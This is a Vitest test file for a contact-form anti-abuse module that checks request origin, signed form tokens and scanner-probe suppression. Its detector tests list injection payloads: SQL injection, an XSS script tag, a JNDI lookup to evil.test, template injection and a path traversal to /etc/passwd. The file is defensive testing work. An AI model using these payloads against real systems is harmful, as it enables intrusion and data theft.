import { beforeEach, describe, expect, it, vi } from 'vitest'

import {
  checkContactRequestOrigin,
  detectContactProbe,
  isPlaceholderPhone,
  isReservedTestEmail,
} from '@/lib/contact/anti-abuse'
import {
  createContactFormToken,
  MAX_FORM_TOKEN_AGE_MS,
  MIN_FORM_SUBMIT_DELAY_MS,
  verifyContactFormToken,
} from '@/lib/contact/form-token'
import { POST, __resetContactRateLimitForTests } from '@/pages/api/contact'

const CONTACT_TOKEN = 'contact-create-token-32-bytes-long'

function makeRequest(
  body: Record<string, unknown>,
  headers: Record<string, string | undefined> = {},
  url = 'https://56xyy.com/api/contact'
) {
  const headerBag = new Headers({ 'Content-Type': 'application/json' })
  for (const [key, value] of Object.entries(headers)) {
    if (value !== undefined) headerBag.set(key, value)
  }
  return new Request(url, {
    method: 'POST',
    headers: headerBag,
    body: JSON.stringify(body),
  })
}

const realChineseLead = {
  name: '李明',
  countryOrRegion: '中国',
  phone: '13922184567',
  company: '广州星辰服饰有限公司',
  email: 'liming@xingchen-apparel.cn',
  service: '鞋服云仓',
  message: '日均发货3000单，想了解挂装云仓与退货质检方案。',
  privacyConsent: 'on',
}

describe('contact anti-abuse protections', () => {
  beforeEach(() => {
    vi.unstubAllEnvs()
    vi.unstubAllGlobals()
    vi.stubEnv('DIRECTUS_URL', 'https://directus.test')
    vi.stubEnv('DIRECTUS_CONTACT_TOKEN', CONTACT_TOKEN)
    __resetContactRateLimitForTests()
  })

  describe('origin and Fetch Metadata gate', () => {
    it.each([
      ['missing Origin and Referer', {}, undefined],
      ['opaque null Origin', { Origin: 'null' }, undefined],
      ['cross-origin Origin', { Origin: 'https://attacker.example' }, undefined],
      ['prefix-spoofed Origin', { Origin: 'https://56xyy.com.attacker.example' }, undefined],
      ['scheme downgrade Origin', { Origin: 'http://56xyy.com' }, { requestProtocol: 'https' }],
      [
        'cross-site Sec-Fetch-Site with matching Origin',
        { Origin: 'https://56xyy.com', 'Sec-Fetch-Site': 'cross-site' },
        undefined,
      ],
      [
        'same-site Sec-Fetch-Site with matching Origin',
        { Origin: 'https://56xyy.com', 'Sec-Fetch-Site': 'same-site' },
        undefined,
      ],
      [
        'navigate Sec-Fetch-Mode',
        {
          Origin: 'https://56xyy.com',
          'Sec-Fetch-Site': 'same-origin',
          'Sec-Fetch-Mode': 'navigate',
        },
        undefined,
      ],
      [
        'document Sec-Fetch-Dest',
        {
          Origin: 'https://56xyy.com',
          'Sec-Fetch-Site': 'same-origin',
          'Sec-Fetch-Dest': 'document',
        },
        undefined,
      ],
      ['mismatched Referer fallback', { Referer: 'https://other.example/contact' }, undefined],
    ])('rejects %s with 403 before rate limiting or storage', async (_label, headers, locals) => {
      const save = vi.fn()
      vi.stubGlobal('fetch', save)

      const response = await POST({
        request: makeRequest(
          { ...realChineseLead, formToken: createContactFormToken({ now: Date.now() - 5_000 }) },
          headers
        ),
        locals,
      } as any)

      expect(response.status).toBe(403)
      await expect(response.json()).resolves.toMatchObject({ code: 'origin_not_allowed' })
      expect(response.headers.get('vary')).toContain('Sec-Fetch-Site')
      expect(save).not.toHaveBeenCalled()
    })

    it('accepts Nginx-proxied http upstream requests when locals.requestProtocol is https', () => {
      const req = makeRequest(
        realChineseLead,
        { Origin: 'https://56xyy.com', 'Sec-Fetch-Site': 'same-origin' },
        'http://56xyy.com/api/contact'
      )
      expect(checkContactRequestOrigin(req, { requestProtocol: 'https' })).toEqual({ ok: true })
    })

    it('attaches Vary headers consistently even on invalid JSON 400 responses', async () => {
      const response = await POST({
        request: new Request('https://56xyy.com/api/contact', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            Origin: 'https://56xyy.com',
            'Sec-Fetch-Site': 'same-origin',
            'Sec-Fetch-Dest': 'empty',
          },
          body: '{invalid-json',
        }),
      } as any)

      expect(response.status).toBe(400)
      await expect(response.json()).resolves.toMatchObject({ code: 'invalid_json' })
      expect(response.headers.get('vary')).toContain('Sec-Fetch-Dest')
    })

    it('falls back to same-origin Referer when Origin and Sec-Fetch-Site are absent', () => {
      const req = makeRequest(realChineseLead, { Referer: 'https://56xyy.com/contact' })
      expect(checkContactRequestOrigin(req)).toEqual({ ok: true })
    })
  })

  describe('signed form token gate', () => {
    it('rejects missing, forged, and tampered tokens with 403', async () => {
      const save = vi.fn()
      vi.stubGlobal('fetch', save)
      const validToken = createContactFormToken({ now: Date.now() - 5_000 })
      const tampered = `${validToken.slice(0, -1)}${validToken.endsWith('A') ? 'B' : 'A'}`

      for (const formToken of [undefined, '', 'not-a-token', tampered]) {
        const response = await POST({
          request: makeRequest(
            { ...realChineseLead, formToken },
            { Origin: 'https://56xyy.com', 'Sec-Fetch-Site': 'same-origin' }
          ),
        } as any)
        expect(response.status).toBe(403)
        await expect(response.json()).resolves.toMatchObject({ code: 'form_token_invalid' })
      }
      expect(save).not.toHaveBeenCalled()
    })

    it('rejects submissions faster than the minimum delay with 400 submitted_too_fast', async () => {
      const save = vi.fn()
      vi.stubGlobal('fetch', save)
      const freshToken = createContactFormToken({ now: Date.now() })

      const response = await POST({
        request: makeRequest(
          { ...realChineseLead, formToken: freshToken },
          { Origin: 'https://56xyy.com', 'Sec-Fetch-Site': 'same-origin' }
        ),
      } as any)

      expect(response.status).toBe(400)
      await expect(response.json()).resolves.toMatchObject({ code: 'submitted_too_fast' })
      expect(save).not.toHaveBeenCalled()
    })

    it('rejects expired tokens (>24h) and future-dated tokens', () => {
      const now = 1_800_000_000_000
      const expired = createContactFormToken({ now: now - MAX_FORM_TOKEN_AGE_MS - 1_000 })
      const future = createContactFormToken({ now: now + 60_000 })
      const justReady = createContactFormToken({ now: now - MIN_FORM_SUBMIT_DELAY_MS })

      expect(verifyContactFormToken(expired, { now })).toEqual({ ok: false, reason: 'expired' })
      expect(verifyContactFormToken(future, { now })).toEqual({ ok: false, reason: 'invalid' })
      expect(verifyContactFormToken(justReady, { now })).toEqual({
        ok: true,
        ageMs: MIN_FORM_SUBMIT_DELAY_MS,
      })
    })
  })

  describe('scanner and probe payload suppression', () => {
    it('silently suppresses the exact probe leads seen in production without calling CMS storage', async () => {
      const save = vi.fn(async () => new Response(null, { status: 204 }))
      const warn = vi.spyOn(console, 'warn').mockImplementation(() => undefined)
      vi.stubGlobal('fetch', save)

      const formToken = createContactFormToken({ now: Date.now() - 10_000 })
      const headers = { Origin: 'https://56xyy.com', 'Sec-Fetch-Site': 'same-origin' }

      const connectivityProbe = await POST({
        request: makeRequest(
          {
            name: 'qa test',
            countryOrRegion: 'test',
            phone: '+8613000000000',
            company: 'qa',
            email: 'qa@example.com',
            service: 'qa',
            message: 'probe connectivity test',
            privacyConsent: 'on',
            formToken,
          },
          headers
        ),
      } as any)

      const sqliProbe = await POST({
        request: makeRequest(
          {
            name: 'qa',
            countryOrRegion: 'test',
            phone: '+8613900000001',
            company: 'qa',
            email: 'qa@example.com',
            service: 'qa',
            message: "t' AND SLEEP(3)--",
            privacyConsent: 'on',
            formToken,
          },
          headers
        ),
      } as any)

      expect(connectivityProbe.status).toBe(200)
      await expect(connectivityProbe.json()).resolves.toEqual({ success: true })
      expect(sqliProbe.status).toBe(200)
      await expect(sqliProbe.json()).resolves.toEqual({ success: true })
      expect(save).not.toHaveBeenCalled()
      expect(warn).toHaveBeenCalledTimes(2)
      warn.mockRestore()
    })

    it.each([
      "t' AND SLEEP(3)--",
      "1' OR 1=1--",
      '1 UNION ALL SELECT username, password FROM users',
      "'; DROP TABLE contact_leads;--",
      '<script>alert(1)</script>',
      '${jndi:ldap://evil.test/a}',
      '{{7*7}}',
      '../../etc/passwd',
    ])('detects injection payload: %s', (message) => {
      expect(
        detectContactProbe({
          name: '李明',
          countryOrRegion: '中国',
          phone: '13922184567',
          company: '广州星辰服饰',
          email: 'liming@xingchen-apparel.cn',
          service: '鞋服云仓',
          message,
        })
      ).toEqual({ suspected: true, reason: 'injection_probe' })
    })

    it('detects RFC 2606 reserved test emails and placeholder phones', () => {
      expect(isReservedTestEmail('qa@example.com')).toBe(true)
      expect(isReservedTestEmail('ops@sub.example.org')).toBe(true)
      expect(isReservedTestEmail('buyer@foo.test')).toBe(true)
      expect(isReservedTestEmail('liming@xingchen-apparel.cn')).toBe(false)

      expect(isPlaceholderPhone('+8613000000000')).toBe(true)
      expect(isPlaceholderPhone('+8613900000001')).toBe(true)
      expect(isPlaceholderPhone('13800138000')).toBe(true)
      expect(isPlaceholderPhone('13912345678')).toBe(true)
      expect(isPlaceholderPhone('13922184567')).toBe(false)
      expect(isPlaceholderPhone('+1 (415) 628-9410')).toBe(false)
      expect(isPlaceholderPhone('+44 20 7000 0001')).toBe(false)
      expect(isPlaceholderPhone('+852 3000 0008')).toBe(false)
    })

    it.each([
      'Need QC; #1 priority is returns',
      '2000 orders/mo; # of SKUs: 400',
      'Brand "Apex" -- looking for Guangzhou warehouse',
      'size 38 and true-to-size fit',
      "kids' and true color inspection",
    ])('does not false-positive on normal English apparel copy: %s', (message) => {
      expect(
        detectContactProbe({
          name: 'Sarah Jenkins',
          countryOrRegion: 'United States',
          phone: '+1 (415) 628-9410',
          company: 'Urban Thread',
          email: 'sarah@urbanthread.co',
          service: '跨境云仓',
          message,
        })
      ).toEqual({ suspected: false })
    })

    it('detects combined multi-field QA placeholders even without reserved email or dummy phone', () => {
      expect(
        detectContactProbe({
          name: 'qa',
          countryOrRegion: 'test',
          phone: '13922184567',
          company: 'qa',
          email: 'ops@real-domain.cn',
          service: '鞋服云仓',
          message: 'hello',
        })
      ).toEqual({ suspected: true, reason: 'probe_signature' })
    })

    it('stores legitimate Chinese and English enquiries without false positives', async () => {
      const save = vi.fn(async () => new Response(null, { status: 204 }))
      vi.stubGlobal('fetch', save)
      const formToken = createContactFormToken({ now: Date.now() - 10_000 })
      const headers = { Origin: 'https://56xyy.com', 'Sec-Fetch-Site': 'same-origin' }

      const zhResponse = await POST({
        request: makeRequest({ ...realChineseLead, formToken }, headers),
      } as any)
      const enResponse = await POST({
        request: makeRequest(
          {
            locale: 'en',
            name: 'Sarah Jenkins',
            countryOrRegion: 'United States',
            email: 'sarah@urbanthread.co',
            phone: '+1 (415) 628-9410',
            company: 'Urban Thread',
            message:
              'Looking to select a warehouse from Guangzhou for Shopify apparel fulfillment.',
            privacyConsent: 'on',
            formToken,
          },
          headers
        ),
      } as any)

      expect(zhResponse.status).toBe(200)
      expect(enResponse.status).toBe(200)
      expect(save).toHaveBeenCalledTimes(2)
    })
  })
})
